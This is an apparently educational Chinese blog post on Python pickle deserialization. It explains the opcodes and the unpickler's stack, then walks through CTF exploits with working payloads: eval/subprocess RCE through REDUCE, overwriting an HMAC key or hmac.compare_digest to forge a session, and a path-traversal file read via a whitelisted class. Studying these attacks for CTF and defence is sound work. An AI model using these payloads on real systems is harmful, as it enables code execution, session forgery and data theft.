---
title: "pickle 反序列化漏洞"
published: 2026-12-18
description: "我看这 opcode 在栈上的操作有如合成大西瓜。"
image: ""
tags: ["pickle"]
category: "CTF"
draft: false
---
> 笔者在 [[geek2026-wp]] 遇到了 pickle 反序列化，可惜当时并没有时间学习并且完成，经过一段时间与 pickle 斗智斗勇后，笔者终于完成了这篇博客，谈谈笔者对于 pickle 的理解，同时也可以作为一篇入门 pickle 反序列化的教程。

## pickle 反序列化

对于一项技术，首先得学会使用，对内在机理有了一定了解，然后才能够较为得心应手地利用，所以在正式谈利用之前，我们先要了解 pickle 反序列化的正常使用方式及原理。

一个字符串、数字的存储或者传输是非常容易的，但是如果一段数据涉及到比较复杂的结构比如类、字典等，我们就要想办法将其转化为便于存储和传输的数据表示，如文本或二进制数据。而这个操作就是序列化。

譬如在处理相互嵌套的键值对数据的时候，有一个十分熟悉的老朋友 —— JSON 序列化。我们所熟知的 JSON 便是将复杂的嵌套数据转化为了用 `{}` `:` 来表示归属关系的字符串。但是在处理一些比如 php 类的私有/公有/受保护属性、python 特有的非通用类 `set` `datetime` 等场景时，JSON 这种跨语言的数据交换格式就很难完整保留所有信息。这时候就要轮到这些语言内部去实现一些对应的序列化方法了。

而 python 中比较知名的序列化库便是我们今天的主角 `pickle` 了，这是个标准库，也就是说你并不需要使用 `pip` 来获取它，这个库中我们需要知道的函数有两个 `dumps()` `loads()` ，接下来我会给出一个代码片段，可以尝试运行来建立对其的初步认知。

```python
import pickle
from dataclasses import dataclass
@dataclass
class vaefans:
	def __init__(self):
		self.name="ckk"
		self.age="18"
p=pickle.dumps(vaefans(),protocol=5)
print(p)
q=pickle.loads(p)
print(q)
print(q.__dict__)
```

得到的输出应该是这样的：

```plain
b'\x80\x05\x958\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x07vaefans\x94\x93\x94)\x81\x94}\x94(\x8c\x04name\x94\x8c\x03ckk\x94\x8c\x03age\x94\x8c\x0218\x94ub.'
vaefans()
{'name': 'ckk', 'age': '18'}
```

上面那一串便是序列化后的产物，是二进制结果，由于存在许多不可见字符，所以**有时会将序列化后的产物进行 base64 编码后传输**，这里附上简单的 base64 编解码 python 实现方式：

```python
import base64
print(base64.b64encode("ckk".encode("utf-8")).decode("utf-8"))    # Y2tr
print(base64.b64decode("Y2tr".encode("utf-8")).decode("utf-8"))   # ckk
```

而可以看出来，经过反序列化后接收返回对象的 `q` 成功保留了类信息 `vaefans` 和参数信息。接下来我们要去攻克的问题就是上面那一串乱码一样的东西究竟承载了什么信息，在 `loads()` 的过程中发生了什么。正所谓“工欲善其事，必先利其器”，为了更好地看清楚序列化后的字符串的结构，python 提供了一个标准库 `pickletools` ：

```python
import pickletools
p=pickletools.optimize(b'\x80\x05\x958\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x07vaefans\x94\x93\x94)\x81\x94}\x94(\x8c\x04name\x94\x8c\x03ckk\x94\x8c\x03age\x94\x8c\x0218\x94ub.')
print(pickletools.dis(p))
```

其中 `pickletools.optimize()` 函数是为了去除一些对我们接下来的分析作用不大且不影响解析的操作符如 `\x94` 即 `MEMOIZE` ，以上代码的输出如下：

```plain
    0: \x80 PROTO      5
    2: \x95 FRAME      47
   11: \x8c SHORT_BINUNICODE '__main__'
   21: \x8c SHORT_BINUNICODE 'vaefans'
   30: \x93 STACK_GLOBAL
   31: )    EMPTY_TUPLE
   32: \x81 NEWOBJ
   33: }    EMPTY_DICT
   34: (    MARK
   35: \x8c     SHORT_BINUNICODE 'name'
   41: \x8c     SHORT_BINUNICODE 'ckk'
   46: \x8c     SHORT_BINUNICODE 'age'
   51: \x8c     SHORT_BINUNICODE '18'
   55: u        SETITEMS   (MARK at 34)
   56: b    BUILD
   57: .    STOP
highest protocol among opcodes = 4
None
```

终于有了一些人能够看懂的文字了。手握这个工具，我们就可以正式进入 pickle 反序列化的分析了。为了理解接下来的东西，需要你对栈有一个基础认知，如果你不知道栈是什么，可以看下这篇文章：[栈 - OI Wiki](https://oiwiki.org/ds/stack/) 。

我们所调用的 `loads()` 函数内部其实调用了 `_Unpickler.load()`（这里我们仅讨论纯 python 实现的版本），对于 `_Unpickler` 而言，其 `load()` 函数声明了两个栈 —— `stack` 和 `metastack` ，整个反序列化的过程有些类似于在栈上进行的“合成大西瓜”游戏。让我们以以上的代码输出为例进行讲解（以下分析中，未特别说明的“栈”均指 `stack` ）。

首先是 `\x80` ，遇到这个字符后程序会尝试读取接下来一个字节，期望是一个范围为 0 至 5 的整数，这声明了接下来这串 pickle 序列化字符串所使用的协议（protocol）版本，一般场景下我们在进行序列化的时候不需要考虑使用的协议版本，会自动使用常量 `DEFAULT_PROTOCOL` 所指向的协议版本。版本迭代优化了一些性能性问题，不过这对于我们初学的小规模 payload 来说差别是不大的，但需要知道的是：较新的 Python 版本通常可以读取较旧协议，而较旧版本通常无法读取新版本新增的协议和操作符。构造 payload 时，应确保使用的协议和操作符不超过目标环境支持的范围。

接下来是 `\x95` ，这个操作符由 Protocol 4 引入，用于声明一个帧的起点，后面跟的数字是这一帧的字节数，程序会将这一帧的所有内容全部读入内存中，然后之后该帧范围内的循环在内存中操作，避免多次进行单个字节的文件读取带来的性能开销。

值得注意的是，这个帧是非必须的，正常来讲我们手动构造的时候也不会去构造它，因为这样徒增构造难度。

以上两个操作符是元信息，与栈上操作无关，接下来的才是重头戏。

`\x8c` 的作用是读入一个字符串，后面跟着的一个字节是字符串的长度，将读入的字符串压进 `stack` 中，也就是说程序依次压栈了 `'__main__'` 、`'vaefans'` 。

接下来这个操作符是一个重点，`\x93` ，它做的动作是依次弹出栈顶的两个字符串，以先弹出的作为 `name` ，后弹出的作为 `module` ，执行函数 `find_class(self,module,name)` 。该函数将 `module` 作为模块名进行 `__import__()` 导入，然后将 `module.name` 压入栈中，对于本代码，相当于把 `__main__.vaefans` 压入栈中。之所以说是重点，是因为这里会引入外部模块，只要是在 `sys.path` 里的模块在无过滤、无沙箱等的正常运行环境下都可以引入，是个可以利用的点。（对于本示例的自定义类，要 `loads()` 该 pickle 反序列化文本必须先定义 `vaefans()` 类）

继续分析，`)` 的作用是向栈内压入一个空元组，接下来是 `\x81` ，它的作用是先从栈上弹出一个元素作为 `args` ，再弹出一个元素作为 `cls` ，然后以 `args` 为参数来实例化一个 `cls` 对象，把得到的对象压入栈中，即 `stack.append(cls.__new__(cls, *args))`（此处示例代码基于源码稍做修改）。

接着是 `}` ，向栈上压入一个空字典。然后是 `(` ，这被称作 `MARK` 操作，它将当前的栈上所有的内容作为单个 `list` 元素压入 `metastack` 中暂存。这个操作符存的目的是为了**构造变长容器**以便带参实例化等用处，比如元组操作有 `TUPLE1` `TUPLE2` `TUPLE3` ，但是对于四个及以上的元素构成的元组，我们就要用 `MARK` 配合上 `TUPLE` 等来进行元组的构造。同时这也有利于嵌套结构的处理。在这一步，我们就能窥见 `metastack` 存在的作用了，deepseek 给出了一个有些形象的描述，如果说 `stack` 是“元素的栈”，那么 `metastack` 就是“栈的栈”。

现在栈空了，四个 `\x8c` 操作压入四个字符串，接着就遇到了 `u` 操作符。这个操作符是多个操作的集合：

1. 将当前栈全部元素转移到 `items` 里面。
2. 将 `metastack` 顶层元素（刚刚说过这个元素是一个栈，或者从实现角度讲是一个  `list` ）弹出，按原顺序压回栈内，也就是复原 `MARK` 操作之前的栈。
3. 取栈顶元素（这里必须是一个 `dict` ），将 `items` 里面的元素两两进行键值配对存入 `dict` 中。

经过这一个操作，我们发现，现在栈里面从顶到底分别是 `{'name': 'ckk', 'age': '18'}` ，`__main__.vaefans()` ，注意后者目前只是一个空对象，但是看上去我们离最终目标只差最后一步了。

下一步，`b` 操作，弹出栈顶作为 `state` ，再取剩下的栈的顶部元素作为 `inst` ，用 `state` 去更新 `inst` 的属性。最后是 `.` 停止操作符，遇到后程序会弹出当前栈顶元素作为整个 `load()` 的返回值，也即是 `__dict__` 为 `{'name': 'ckk', 'age': '18'}` 的 `vaefans` 实例，至此我们的反序列化过程宣告成功！

通过以上实例的分析我相信你一定能够对整个反序列化过程有了一个更好的了解了，接下来，我会列出常见的操作符：

| 操作符 | 名称 | 操作 |
| --- | --- | --- |
| `\x80` | `PROTO` | 读取后面的一个字节，将其作为协议版本号保存。该操作不改变数据栈。 |
| `\x95` | `FRAME` | 读取后面的八个字节，将其解释为当前帧的长度。该操作主要用于批量读取数据，不直接操作数据栈。 |
| `\x8c` | `SHORT_BINUNICODE` | 读取后面的一个字节作为字符串长度，再读取相应长度的 UTF-8 字符串，并将该字符串压入栈顶。 |
| `X` | `BINUNICODE` | 读取后面的四个字节作为字符串长度，再读取相应长度的 UTF-8 字符串，并将该字符串压入栈顶。 |
| `V` | `UNICODE` | 读取直到换行符 `\n` 的内容，将其解析为字符串并压入栈顶。 |
| `S` | `STRING` | 读取直到换行符 `\n` 的内容，去除首尾的单引号或双引号后，将结果作为字符串压入栈顶。 |
| `]` | `EMPTY_LIST` | 创建一个空列表 `[]`，并将其压入栈顶。 |
| `}` | `EMPTY_DICT` | 创建一个空字典 `{}`，并将其压入栈顶。 |
| `)` | `EMPTY_TUPLE` | 创建一个空元组 `()`，并将其压入栈顶。 |
| `(` | `MARK` | 将当前栈保存到 `metastack` 中，并清空当前数据栈。之后压入的元素就属于这个 `MARK` 的范围，直到遇到使用该标记的操作。 |
| `t` | `TUPLE` | 取出当前栈中最近一个 `MARK` 之后的全部元素，将它们按原顺序组成元组；恢复 `MARK` 之前的栈，再将该元组压入栈顶。 |
| `u` | `SETITEMS` | 取出当前栈中最近一个 `MARK` 之后的全部元素，将它们按“键、值”两两配对；恢复 `MARK` 之前的栈，并取栈顶对象作为字典，将这些键值对写入该字典。 |
| `c` | `GLOBAL` | 从后续两行读取模块名和对象名，调用 `find_class(module, name)` 获取对象，并将该对象压入栈顶。 |
| `\x93` | `STACK_GLOBAL` | 先弹出栈顶元素作为对象名 `name`，再弹出下一个元素作为模块名 `module`；调用 `find_class(module, name)` 获取对象，并将该对象压入栈顶。 |
| `\x81` | `NEWOBJ` | 先弹出栈顶元素作为参数元组 `args`，再弹出下一个元素作为类对象 `cls`；执行 `cls.__new__(cls, *args)` 创建实例，并将得到的实例压入栈顶。 |
| `R` | `REDUCE` | 先弹出栈顶元素作为参数元组 `args`，再弹出下一个元素作为可调用对象 `func`；执行 `func(*args)`，并将返回值压入栈顶。 |
| `b` | `BUILD` | 先弹出栈顶元素作为对象状态 `state`，再弹出下一个元素作为对象实例 `inst`；如果 `inst` 定义了 `__setstate__()`，则调用 `inst.__setstate__(state)`；否则通常根据 `state` 更新 `inst` 的属性。状态恢复完成后，将 `inst` 压回栈顶。 |
| `.` | `STOP` | 取出栈顶对象，结束反序列化，并将该对象作为 `loads()` 的返回值。 |

这里说一下 `BUILD` ，其用于恢复对象状态。它会从栈中取出 `state` 和对象 `inst`。如果对象定义了 `__setstate__()`，pickle 会调用 `inst.__setstate__(state)`，由该方法自行决定如何恢复状态；如果没有定义该方法，则通常会将字典形式的状态更新到对象的 `__dict__` 中。这里的 `__setstate__()` 往往可能成为一个突破口，用后端自己的工具来执行敏感操作。

有了这些知识，我们就可以正式进入反序列化的利用章节啦！

## 反序列化的利用

### REDUCE 的诱惑

从上面的表格我们可以看出来，`REDUCE` 操作可以执行一个函数并且返回值，我仿佛看到了一个诱人的 RCE 正在向我招手。它为什么会存在呢？这与魔术方法 `__reduce__()` 有关：

```python
def __reduce__(self):
	return (self.__class__,(self.value,))
```

`__reduce__()` 通常在**序列化阶段**被调用，用于提供反序列化时重建对象所需的可调用对象及其参数，反序列化阶段再根据这组信息执行相应调用，以第一个元素为 `callable` ，第二个元素为 `*args`（这是一个传递位置参数用的元组）去执行 `callable(*args)` ，这里就是调用了构造函数。但是第一个参数能传入的可以是任何可调用对象，正如我们之前分析的那样，只不过是将栈上两个元素拼起来动态地进行函数的执行。也就是说我们也可以通过 `STACK_GLOBAL` 之类的操作符取得 `os.system` 、`subprocess.Popen` `open` 等可调用对象（而且这并不需要源程序曾经显式导入过对应的库），然后配合 `REDUCE` 完成执行。

不过正如前面所说，整个反序列化只不过是在栈上进行的“合成大西瓜”，我们完全没必要管 `__reduce__()` 的行为，我们只需要知道 `REDUCE` 操作可以执行函数并把返回值压栈，那我们自然可以想到将某一步的 `SHORT_BINUNICODE` 之类的替换为 `REDUCE` ，然后让 `REDUCE` 的结果被顶替到最终构造的对象里面去。

让我们来看一下下面这个例子，初步体会一下 `REDUCE` 的利用方法。

我们的目标是输入一个经过 base64 编码后的序列化数据，使得输出包含指令 `id` 的结果。注意正常来讲后端控制台的输出我们是看不到的，我们只能收到包含部分筛选出来的值的 HTTP 响应（当然有时候甚至没有回显，那就只能使用外带手段），我们这次用 `print()` 来模拟得到的值。

```python
import pickle
import base64
class vaefans:
	def __init__(self):
		self.name="ckk"
		self.age=18
p=base64.b64decode(input())
q=pickle.loads(p)
print(f"name = {q.name},age = {q.age}")
```

我们先借助 `dumps()` 函数获取一个初始的文本并进行 `pickletools.optimize()` ：

```python
b'\x80\x05\x95-\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x8c\x07vaefans\x93)\x81}(\x8c\x04name\x8c\x03ckk\x8c\x03ageK\x12ub.'
```

我们尝试构造一个 `REDUCE` 操作来替代压入字符串的操作 `\x8c\x03ckk` ，需要注意的是，由于 `REDUCE` 操作的限制，我们并无法构造出如 `stdout=True` 这样的指定关键字的参数，只能传入元组来构造基于位置的参数。最简单的，我们可以使用 `eval()`
来解决这个问题。

先分析具体的操作，首先我们要得到 `eval()` 这个对象，我们可以拼接出 `builtins.eval` 即可

```
Vbuiltins\nVeval\n\x93
```

这里采用了 `'V'` 操作符是因为其直接读入一整行（即以 `\n` ）结尾的文本，不像 `\x8c` 那样还要我们手动计算构造字符串的长度。这个操作符是 Protocol 0 中经典操作符，这个协议里的大部分操作符都很符合人类操作习惯，常见于我们的手动构造。

下一步是要构造其参数元组，我们只需要一个参数 `"__import__('subprocess').run('id',capture_output=True,text=True).stdout"` ：

```
(V__import__('subprocess').run('id',capture_output=True,text=True).stdout\nt
```

现在栈上应该有一个 `__builtins__.eval` 对象和一个参数元组了，再加上一个 `'R'` ，我们就可以将 `id` 命令的返回值压入栈中啦。

```
b'\x80\x05\x95\x85\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x8c\x07vaefans\x93)\x81}(\x8c\x04nameVbuiltins\nVeval\n\x93(V__import__(\'subprocess\').run(\'id\',capture_output=True,text=True).stdout\ntR\x8c\x03ageK\x12ub.'
```

将以上代码编码为 base64 后输入我们给出的测试程序，成功在 `name` 中得到 `id` 命令的内容。

成功构造了 RCE 的笔者尾巴都要翘到天上了，当然，这只是最基础的操作，在实际场景中，往往不会让你这么舒适地一个简单的 `REDUCE` 就攻陷了。

![翘家人](/assets/images/posts/pickle-fan-xu-lie-hua-lou-dong/01-pickle-fan-xu-lie-hua-lou-dong.png)

在后文的 _pickle_40k_ 章节里会讨论比较复杂的 pickle 利用场景，但是在那之前，先让我们看看一些别的内容。

### 不只是 REDUCE

pickle 的 opcode 那么多，怎么会只有一个漏洞呢（笑），让我再来看看在直接的 `'R'` 之外还有什么利用姿势吧。

[watevrCTF-2019 Pickle Store](https://github.com/wat3vr/watevrCTF-2019/tree/master/challenges/web/pickle%20store) ，或者你也可以在 ctf$^2$ 上找到它。网络上与这道题相关的解法大多集中于 `REDUCE` 进行反弹 shell 。但是，倘若这道题平台不出网怎么办？笔者这里有两种方法，一种仍然使用了 `REDUCE` ，而另一种采用了更为奇妙的做法。

对于本题，题目要求我们买一个价值 1000 美元的 <s>黄瓜</s> Flag Pickle ，但是我们总共才拥有 $500 。查看本地的 `cookie` 会发现里面有一个 `session` 字段，内容是 base64 ：

```plain
gAN9cQAoWAUAAABtb25leXEBTfQBWAcAAABoaXN0b3J5cQJdcQNYEAAAAGFudGlfdGFtcGVyX2htYWNxBFggAAAAYWExYmE0ZGU1NTA0OGNmMjBlMGE3YTYzYjdmOGViNjJxBXUu
```

解码后发现是 pickle 序列化字符串，在 python 中反序列化可以看出这是一个简单的字典结构，存储了我们的金钱和购买记录：

```python
>>> a=pickle.loads(b'\x80\x03}q\x00(X\x05\x00\x00\x00moneyq\x01M\xf4\x01X\x07\x00\x00\x00historyq\x02]q\x03X\x10\x00\x00\x00anti_tamper_hmacq\x04X \x00\x00\x00aa1ba4de55048cf20e0a7a63b7f8eb62q\x05u.')
>>> a
{'money': 500, 'history': [], 'anti_tamper_hmac': 'aa1ba4de55048cf20e0a7a63b7f8eb62'}
```

但是注意到后面有一个 `anti_tamper_hmac` ，有 mac 码校验意味着我们不能直接修改前面的数据来达到篡改金钱数量的目的。这也就是大部分解采取反弹 shell 直接拿到 flag 的方法的原因。但是当我们换一个思路，校验大概率发生在反序列化之后，因为 mac 肯定得先反序列化出原字典才能开始计算和比较。那如果我们在反序列化的过程中污染了密钥，那不就可以让我们的伪造数据通过校验了吗。

基于这个思想，我们可以开始构造我们的 payload 。当然，本题比较特殊，密钥的变量名并无法通过信息搜集得到，作者是通过源码来得知其为全局变量 `key` 的。但是从理论上来讲这个弱名称是能够被猜出来的，毕竟猜猜乐也是黑盒不得不品的一环（）

在操作之前我们使用 `global key` 声明，来确保后续赋值针对的是执行这段代码时所用的全局命名空间。也就是说我们需要构造 `REDUCE` 进行以下操作：

```python
global key
key = b'keyofchokkaku'
```

由于这里存在 `global` 操作符，并不是直接的函数，所以我们实际上选择传给 `REDUCE` 的是 `exec()` ，然后将上述代码块传入作为参数。

```python
b"\x80\x03cbuiltins\nexec\nq\x00X2\x00\x00\x00global key;key=b'66666666666666666666666666666666'q\x01\x85q\x02R."
```

将上述的字符串去掉结尾的 `.` 后拼在去掉了开头的协议声明的原序列化字符串前面：

```python
b"\x80\x03cbuiltins\nexec\nq\x00X2\x00\x00\x00global key;key=b'66666666666666666666666666666666'q\x01\x85q\x02Rq\x03}q\x00(X\x05\x00\x00\x00moneyq\x01M\x10'X\x07\x00\x00\x00historyq\x02]q\x03X\x10\x00\x00\x00anti_tamper_hmacq\x04X \x00\x00\x00ccb487eec1cb66dda8d00a8121aeb4bfq\x05u."
```

然后就可以编码后进行上传了。更多细节可以见这一篇博客[利用python反序列化覆盖秘钥——watevrCTF-2019:Pickle Store的第二种解法 · 先知社区](https://xz.aliyun.com/news/6916)。值得注意的是，根据源码来看本题中的 `key` 是应用模块的全局变量，且反序列化和后续 hmac 校验都发生在同一模块环境中，因此才出现了这种非预期解。

再更进一步，如果 `R` 也被禁用了呢？

我们前面给出的表格中提到过 `\x93`。`STACK_GLOBAL` 会通过 `find_class` 解析模块和对象名称，并将得到的对象压入栈中。这里取得的是模块实际的 `__dict__` 对象。因此，后续使用 `SETITEMS` 原地修改这个字典，就会影响模块属性的查找结果。该过程等价于：

```python
hmac.__dict__["compare_digest"] = operator.concat
```

有了这个知识，对于本题，我们就可以考虑覆盖校验函数。按照习惯，python 开发者对 hmac 的检验是使用 `hmac.compare_digest()` 进行的。根据这个习惯，我们可以选择覆盖 `hmac.compare_digest` 为 `operator.concat` 。这样子也就是让要判断的表达式变为 `computed` 与我们的 `anti_tamper_hmac` 字符串连接的结果，由于其恒不为空字符串，也就恒为真。

由这个思路我们可以构造以下 payload ：

```python
b"\x80\x04\x8c\x04hmac\x8c\x08__dict__\x93(\x8c\x0ecompare_digest\x8c\x08operator\x8c\x06concat\x93u0}\x94(\x8c\x05money\x94M\x10'\x8c\x07history\x94]\x94\x8c\x10anti_tamper_hmac\x94\x8c\x01x\x94u."
```

将其编码后放入 `session` 中，点击购买 Flag Pickle 即可丝滑得到结果。

![成功购买 Flag](/assets/images/posts/pickle-fan-xu-lie-hua-lou-dong/02-pickle-fan-xu-lie-hua-lou-dong.png)

### pickle_40k

接下来来看看 _[GeekChallenge2026] pickle_40k_ ，先给出[原赛题仓库](https://github.com/SycloverTeam/GeekChallenge2026/tree/main/Web/Week3/pickle_40K)的链接。

首先进行信息搜集，可以在“领取调度令”处得到一个 base64 字符串，解码后得到以下内容：

```python
b'\x80\x04\x95\x94\x01\x00\x00\x00\x00\x00\x00\x8c\napp.relics\x94\x8c\rDispatchOrder\x94\x93\x94)\x81\x94}\x94(\x8c\x07seal_id\x94\x8c\x0cASTRA-4D2E9F\x94\x8c\tclearance\x94\x8c\x1cAdministratum logistic-grade\x94\x8c\tissued_by\x94\x8c\x1cMagos Logisticae Hestaphon-9\x94\x8c\x08priority\x94\x8c\x0ctithe-normal\x94\x8c\x05fleet\x94\x8c%Adeptus Administratum Tithe Convoy 73\x94\x8c\x08regiment\x94\x8c"Armageddon Steel Legion Detachment\x94\x8c\x0bdestination\x94\x8c&Ultima Segmentum / Vigilus relay orbit\x94\x8c\tmunitions\x94]\x94(\x8c\x16chimera track assembly\x94\x8c\x0bplasma coil\x94\x8c\x12corpse-starch pack\x94eub.'
```

这明显就是一个 python 的 pickle 序列化字符串，且向我们暴露了服务端的类结构。正如之前所说，我们可以让 RCE 的结果进入这一堆类成员中的某一个从而达到回显的目的。

先尝试构造简单的 `REDUCE` 来看看，我们随机选择一个幸运儿属性将其替换为以下内容：

```python
b'cbuiltins\nexec\np0\n0g0\n(S\'import subprocess; subprocess.X = subprocess.run(\\\'id\\\', capture_output=True, text=True).stdout\'\ntRcsubprocess\nX\np1\n0g1\n'
```

一看返回：`machine spirit rejected the edict: UnpicklingError` ，被可恶的机魂给拒绝了！让我们进行关键词 fuzz 来探测机魂的虚实。

```python
import base64
import requests
from bs4 import BeautifulSoup

URL="http://127.0.0.1:10083/import"

def post(s):
    token=base64.b64encode(b'\x80\x04\x8c\napp.relics\x8c\rDispatchOrder\x93)\x81}(\x8c\x07seal_idS\''+s.encode()+b'\'\n\x8c\tclearance\x8c\x1cAdministratum logistic-grade\x8c\tissued_by\x8c\x1cMagos Logisticae Hestaphon-9\x8c\x08priority\x8c\x0ctithe-normal\x8c\x05fleet\x8c%Adeptus Administratum Tithe Convoy 73\x8c\x08regiment\x8c"Armageddon Steel Legion Detachment\x8c\x0bdestination\x8c&Ultima Segmentum / Vigilus relay orbit\x8c\tmunitions](\x8c\x16chimera track assembly\x8c\x0bplasma coil\x8c\x12corpse-starch packeub.').decode()
    html=requests.post(URL,data={"profile":token}).text
    soup=BeautifulSoup(html,"html.parser")
    return f"{soup.find(id='result-panel').get_text(' ', strip=True)}\n"

for kw in ["os", "system", "popen", "eval", "exec", "__import__", "subprocess", "pickle", "builtins", "flag", "GLOBAL", "reduce", "R"]:
    print(kw,post(kw))
```

结果非常 Amazing 啊，所有的字符都是 `LOADED` 的，也就是说阻拦我们的并不是字符串 WAF 。

那就是后台对 `find_class` 做了限制了，让我们对 `GLOBAL` 的限制进行 fuzz 探测：

```python
import base64
import requests
from bs4 import BeautifulSoup

URL="http://127.0.0.1:10083/import"

def post(s,t):
    token=base64.b64encode(f"c{s}\n{t}\n.".encode()).decode()
    html=requests.post(URL,data={"profile":token}).text
    soup=BeautifulSoup(html,"html.parser")
    return f"{soup.find(id='result-panel').get_text(' ',strip=True)}\n"

for kw in [("os", "system"), ("os", "popen"), ("subprocess", "run"), ("builtins", "eval"), ("builtins", "exec"), ("pickle", "loads"), ("app.relics", "DispatchOrder")]:
    print(kw,post(*kw))
```

结果是除了最后一个全部都被报了 `UnpicklingError` ，也就是说全部都被限制了。这时候考虑从题目本身入手，看一下还有没有别的信息，然后发现在 `/archive?name=public/servitor_notice.txt` 下有一个关键信息：

```plain
Servitor notice:

Only registered relics may be loaded by the dispatch terminal.
Fragments recovered from old crusade archives are synchronized when their state is restored.
```

从旧十字军团档案中恢复的碎片会在状态恢复的时候被同步。这个听上去就像是在反序列化我们的“调度令”的时候会调用某个神秘的对象来进行同步旧有的文件，可以猜测这是个突破口。由于这是黑盒问题，所以我们只能通过关键字 `fuzz` 来爆破出这个可能的白名单对象。根据题目的命题法则，该对象大概率是挂载在 `app.relics` 下，且由两个单词进行 Pascal 命名法。

```python
import base64
import requests
from bs4 import BeautifulSoup
from itertools import permutations

URL="http://127.0.0.1:10083/import"
A=["Archive","Fragment","Synchronized","Crusade","Restored","Recovered"]

def post(t):
    token=base64.b64encode(f"capp.relics\n{t}\n.".encode()).decode()
    html=requests.post(URL,data={"profile":token}).text
    soup=BeautifulSoup(html,"html.parser")
    return f"{soup.find(id='result-panel').get_text(' ',strip=True)}\n"

for kw in [f"{a}{b}" for a,b in permutations(A,2)]:
    print(kw, post(kw))
```

```plain
ArchiveFragment 调度令核验失败 REJECTED machine_spirit dispatch edict must contain a DispatchOrder

ArchiveSynchronized 调度令核验失败 REJECTED machine_spirit machine spirit rejected the edict: UnpicklingError

...
```

如上，只有 `ArchiveFragment` 展现出了不一样的报错，也就是说没有被名单给过滤掉。这个对象就是隐藏在黑盒中的一个重要突破口。

接下来就是利用这个对象了，正如之前对其描述的那样，这是一个恢复旧有档案的对象，正如前面所说 `when their state is restored` ，这能让我们想到 `__setstate__` 。这是在提醒我们可以对这个对象进行 `BUILD` 来获取所谓恢复的碎片，但是想要 `BUILD` 得知道要传入什么 `state` ，让我们先用这个对象尝试实例化一个空实例到属性里看看会返回什么：

```python
import base64
import requests
from bs4 import BeautifulSoup

URL="http://127.0.0.1:10083/import"

def post():
    payload=b"capp.relics\nArchiveFragment\n)\x81"
    token=base64.b64encode(b'\x80\x04\x8c\napp.relics\x8c\rDispatchOrder\x93)\x81}(\x8c\x07seal_id\x8c\x05ASTRA\x8c\tclearance\x8c\x1cAdministratum logistic-grade\x8c\tissued_by\x8c\x1cMagos Logisticae Hestaphon-9\x8c\x08priority\x8c\x0ctithe-normal\x8c\x05fleet\x8c%Adeptus Administratum Tithe Convoy 73\x8c\x08regiment\x8c"Armageddon Steel Legion Detachment\x8c\x0bdestination\x8c&Ultima Segmentum / Vigilus relay orbit\x8c\tmunitions]('+payload+b'eub.').decode()
    html=requests.post(URL,data={"profile":token}).text
    soup=BeautifulSoup(html,"html.parser")
    return f"{soup.find(id='result-panel').get_text(' ',strip=True)}\n"

print(post())
```

```plain
调度令已载入 LOADED seal_id ASTRA clearance Administratum logistic-grade issued_by Magos Logisticae Hestaphon-9 priority tithe-normal fleet Adeptus Administratum Tithe Convoy 73 regiment Armageddon Steel Legion Detachment destination Ultima Segmentum / Vigilus relay orbit munitions 档案碎片已恢复 (fragment_id=unindexed; archive_path=; content=)
```

可以看出来这个对象有三个属性，分别是 `fragment_id`  `archive_path` `content` ，其中最有用的就是 `archive_path` 了，我们或许有可能据此构造任意文件读取。让我们构造一个含有路径参数的字典：

```python
payload=b"capp.relics\nArchiveFragment\n)\x81}(Varchive_path\nV/flag\nub"
```

```plain
调度令已载入 LOADED seal_id ASTRA clearance Administratum logistic-grade issued_by Magos Logisticae Hestaphon-9 priority tithe-normal fleet Adeptus Administratum Tithe Convoy 73 regiment Armageddon Steel Legion Detachment destination Ultima Segmentum / Vigilus relay orbit munitions 档案碎片已恢复 (fragment_id=unindexed; archive_path=/flag; content=archive path rejected)
```

发现被拒绝了，可能是对绝对路径进行了关键词屏蔽。让我们尝试进行路径穿越，最终从 `../../../flag` 获取到了 `flag` 。最终 exp 如下：

```python
import base64
import requests
from bs4 import BeautifulSoup

URL="http://127.0.0.1:10083/import"

def post():
    payload=b"capp.relics\nArchiveFragment\n)\x81}(Varchive_path\nV../../../flag\nub"
    token=base64.b64encode(b'\x80\x04\x8c\napp.relics\x8c\rDispatchOrder\x93)\x81}(\x8c\x07seal_id\x8c\x05ASTRA\x8c\tclearance\x8c\x1cAdministratum logistic-grade\x8c\tissued_by\x8c\x1cMagos Logisticae Hestaphon-9\x8c\x08priority\x8c\x0ctithe-normal\x8c\x05fleet\x8c%Adeptus Administratum Tithe Convoy 73\x8c\x08regiment\x8c"Armageddon Steel Legion Detachment\x8c\x0bdestination\x8c&Ultima Segmentum / Vigilus relay orbit\x8c\tmunitions]('+payload+b'eub.').decode()
    html=requests.post(URL,data={"profile":token}).text
    soup=BeautifulSoup(html,"html.parser")
    return f"{soup.find(id='result-panel').get_text(' ',strip=True)}\n"

print(post())
```

## 后记

在 pickle 的使用过程中，作者遇到了一些问题，总结了一些经验：

1. 有的时候，我们不必显式指定协议，但有些情况下这是必须的。比如虽然 `find_class` 支持自动处理用点号嵌套的属性如 `app.config` ，但是它仅会在 `self.proto >= 4 and '.' in name` 的时候这样对 `name` 即 `GLOBAL` 等的第二个参数这样做。不指定协议的话默认 `self.proto = 0` ，就不会走嵌套处理的分支，会报错 `AttributeError: module '__main__' has no attribute 'app.config'` 。
2. 我们会很经常在 `pickle.dumps()` 的输出结果中看到一些很奇怪的字符，比如 `b'\x95-\x00\x00\x00\x00\x00\x00\x00'` 里的 `'-'` 。这其实是 python 输出显示的一个机制，python 的 `bytes` 表示会对部分可打印 ASCII 字节直接显示，对特殊字符和不可打印字节使用转义形式。比如上式其实就等于 `b'\x95\x2D\x00\x00\x00\x00\x00\x00\x00'` 。注意不只是可见字符，这个值如果是 `\x0A` 的话还会输出成 `\n` 。

如果你想对 pickle 有更深入的了解，最好的方法就是去阅读它的源码，你可以在 python 中使用 `pickle.__file__` 来获取 `pickle.py` 在本机的路径。

这是笔者第一次尝试去阅读一个第三方库的源码，在如今的 AI 时代，阅读源码的难度远低于以前，而且 pickle 库的源码也并不会很难以理解，是一个很好的试手机会。

另外，本文部分内容构架参考了 [从零开始python反序列化攻击：pickle原理解析 & 不用reduce的RCE姿势 - 知乎](https://zhuanlan.zhihu.com/p/89132768?share_code=16x2MqmBj4F0c&utm_psn=2108201026260157088) ，这也是笔者在初遇 pickle 无所适从的时候带领笔者走出迷雾的一篇好文章，讲得很细致，感谢那位师傅。虽然该文较久远，所述版本相对当前主流版本略有些老旧，但也可作初步的参考。
